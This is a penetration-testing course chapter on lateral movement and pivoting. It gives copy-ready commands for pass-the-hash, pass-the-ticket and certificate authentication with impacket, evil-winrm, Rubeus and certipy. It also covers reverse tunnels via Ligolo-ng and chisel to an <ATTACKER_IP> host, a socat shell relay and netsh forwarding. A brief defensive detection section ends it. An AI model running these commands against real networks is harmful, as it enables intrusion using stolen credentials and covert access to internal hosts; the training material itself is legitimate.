---
title: "Lateral Movement, Pivoting, Tunneling & Port Forwarding"
description: "Unified network traversal and lateral movement guide: Pass-the-Hash, Pass-the-Ticket, Pass-the-Certificate, SSH forwarding, Ligolo-ng, Chisel, Sshuttle, Socat, Netsh/Plink, double pivoting, and covert DNS/ICMP tunnels."
chapter: 8
phase: "Lateral Movement"
difficulty: "intermediate"
order: 8
tags: ["pivoting", "tunneling", "ligolo-ng", "chisel", "ssh", "pth", "ptt", "lateral-movement"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Active Directory Under the Hood"
    href: "/blog/active-directory-domain-authentication/"
---

## Mental Model

Real enterprise networks are segmented into **DMZs, workstations, internal server VLANs, and restricted management subnets**. Lateral movement answers *how you authenticate* to the next host; pivoting answers *how you route traffic* through compromised hosts to reach subnets your operator box cannot route to directly.

```text
Operator Box ──[ Tunnel / Relay ]──> Pivot Host (Dual-Homed) ──> Internal Subnet (172.16.x.0/24)
```

---

## 1. Lateral Movement Without Plaintext Passwords

### Pass-the-Hash (PtH — NTLM)

NTLM authenticates using the **NT hash directly**, never the plaintext password.

```bash
# SMB command execution & remote shell
nxc smb <TARGET_IP> -u Administrator -H <NT_HASH> -x "whoami"
impacket-psexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>
impacket-wmiexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>
evil-winrm -i <TARGET_IP> -u Administrator -H <NT_HASH>

# RDP via Restricted Admin Mode
xfreerdp3 /v:<TARGET_IP> /u:Administrator /pth:<NT_HASH>
```

### Pass-the-Ticket (PtT — Kerberos)

Use a stolen `.kirbi` (Windows/Rubeus) or `.ccache` (Linux/Impacket) ticket to impersonate the identity over Kerberos.

```bash
# Linux: convert .kirbi <-> .ccache and load into session
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=$(pwd)/ticket.ccache
impacket-psexec -k -no-pass <DOMAIN>/<USER>@<TARGET_FQDN>
evil-winrm -i <TARGET_FQDN> -r <DOMAIN>
```

```cmd
# Windows: inject ticket into current logon session with Rubeus
Rubeus.exe ptt /ticket:ticket.kirbi
klist
```

### Pass-the-Certificate (PKINIT / AD CS)

When a `.pfx` user/computer certificate is obtained (often via AD CS ESC1–ESC8 or machine store extraction), request a Kerberos TGT and recover the NT hash via **PKINIT**:

```bash
certipy-ad auth -pfx user.pfx -dc-ip <DC_IP>
# Outputs both .ccache TGT and NT hash via UnPAC-the-Hash!
```

---

## 2. Modern Pivoting Comparison

| Tool | Protocol | Speed & UX | Best Use Case |
|---|---|---|---|
| **`ligolo-ng`** | TUN interface + TLS | **Fastest, no `proxychains` needed** | Default modern choice for multi-subnet assessments |
| **SSH (`-L`/`-R`/`-D`)** | SSH | Very fast, native | When SSH access exists on Linux/Windows pivot |
| **`chisel`** | HTTP/WebSocket | Fast, firewall-friendly | When only HTTP/S egress works from pivot |
| **`sshuttle`** | SSH + transparent proxy | Easy, auto-routes subnets | Linux-to-Linux transparent subnet routing |
| **`socat`** | Raw TCP/UDP relay | Lightweight | Simple single-port forward or reverse shell relay |
| **`netsh` / `plink.exe`** | Built-in Windows / SSH | Zero binary drop (`netsh`) | Windows pivot hosts without third-party tools |

---

## 3. SSH Port Forwarding & SOCKS Tunneling

```bash
# Local Forward (-L): reach internal 127.0.0.1:8888 (e.g. Jupyter) via your localhost:8888
ssh -L 8888:127.0.0.1:8888 user@<PIVOT_IP>

# Remote / Reverse Forward (-R): expose internal port back to attacker
ssh -R 9000:127.0.0.1:8000 user@<ATTACKER_IP>

# Dynamic SOCKS5 Proxy (-D): route any tool via proxychains4
ssh -D 1080 -N -f user@<PIVOT_IP>
# Verify /etc/proxychains4.conf ends with: socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn -p 445,3389 <INTERNAL_IP>
```

> **Note:** Always use TCP Connect (`-sT`) and `-Pn` through SOCKS proxies—SYN scans (`-sS`) and ICMP pings cannot traverse SOCKS5.

---

## 4. Ligolo-ng (Native TUN Routing — Recommended)

Unlike SOCKS proxies, **Ligolo-ng** creates a virtual kernel TUN interface (`ligolo`), letting you run `nmap`, `nxc`, `bloodhound`, and `evil-winrm` **directly** against internal IPs with no `proxychains`.

```bash
# Attacker: create TUN & start proxy
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# Pivot target (Linux/Windows): connect back
./agent -connect <ATTACKER_IP>:11601 -ignore-cert

# Inside Ligolo proxy console:
ligolo-ng » session          # Select agent
ligolo-ng » start            # Start tunnel
# Attacker: add route to internal subnet
sudo ip route add 172.16.5.0/24 dev ligolo
```

---

## 5. Chisel, Double Pivoting & Windows Native Forwarding

### Chisel (Reverse SOCKS5 over HTTP/WebSocket)

```bash
# Attacker
./chisel server --reverse -p 8000

# Pivot target
./chisel client <ATTACKER_IP>:8000 R:socks
# Default listens on attacker 127.0.0.1:1080 (proxychains4)
```

### Double Pivoting (Host A -> Subnet 1 -> Host B -> Subnet 2)

Chain a second tunnel inside the first—either by running a second `ligolo` listener/route on the attacker (`1081` for Chisel, or `listener_add` in Ligolo-ng) so traffic traverses:

```text
Attacker ──> Pivot A (10.10.x.x) ──> Pivot B (172.16.1.x) ──> Target (172.16.2.x)
```

### Windows Built-In `netsh` Port Forwarding (Requires Admin)

```cmd
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.5.10
# Verify & clean up afterward:
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

### Socat Relay (Simple Bind/Reverse Shell Redirection)

```bash
# Forward incoming connections on pivot:8443 to attacker:4444
socat TCP4-LISTEN:8443,fork TCP4:<ATTACKER_IP>:4444
```

### Restrictive Egress: DNS & ICMP Tunneling

When TCP egress is completely blocked, covert encapsulation tools (`dnscat2` / `iodine` over UDP 53, `ptunnel-ng` over ICMP) provide low-bandwidth C2/SOCKS fallback—at the cost of high query anomaly visibility.

---

## 6. Defensive Detection

- Monitor **Event ID 4624** (Logon Type `3` network / `9` NewCredentials) and **Event ID 4672** for anomalous admin reuse across workstations (lateral movement).
- Detect **netsh `portproxy`** creation (`HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4`).
- Enforce **Protected Users** security group, tiering (Tier 0 / 1 / 2), **Local Administrator Password Solution (LAPS)**, and micro-segmentation blocking workstation-to-workstation SMB/WinRM/RDP.

---

## Next Step

With lateral movement and subnet routing mastered, enter **Chapter 09: Active Directory Architecture, Protocols & Enumeration**.
